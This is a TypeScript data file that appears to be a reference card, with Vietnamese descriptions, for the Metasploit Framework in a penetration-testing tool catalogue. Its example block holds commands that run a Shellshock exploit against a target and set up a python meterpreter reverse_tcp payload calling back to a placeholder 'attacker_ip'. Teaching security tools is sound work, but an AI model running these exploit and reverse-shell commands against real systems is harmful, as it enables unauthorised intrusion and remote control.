import type { KaliTool } from "../vulnerabilities";

export const metasploitFrameworkTool: KaliTool = {
  name: "Metasploit Framework",
  category: "Exploitation",
  description:
    "Framework kiểm thử thâm nhập mạnh nhất. Chứa hàng nghìn exploits, payloads, và auxiliary modules.",
  usage: "msfconsole",
  flags: [
    { flag: "search", desc: "Tìm modules" },
    { flag: "use", desc: "Chọn module" },
    { flag: "set", desc: "Đặt option" },
    { flag: "exploit/run", desc: "Chạy module" },
    { flag: "sessions", desc: "Quản lý sessions" },
    { flag: "info", desc: "Xem thông tin module" },
    { flag: "show options", desc: "Xem options cần thiết" },
  ],
  example: `# Khởi động
msfconsole

# Tìm exploit
msf> search type:exploit platform:linux apache

# Sử dụng exploit
msf> use exploit/multi/http/apache_mod_cgi_bash_env_exec
msf> set RHOSTS target.com
msf> set TARGETURI /cgi-bin/vulnerable.cgi
msf> exploit

# Web delivery
msf> use exploit/multi/script/web_delivery
msf> set target 1
msf> set payload python/meterpreter/reverse_tcp
msf> set LHOST attacker_ip
msf> exploit`,
};
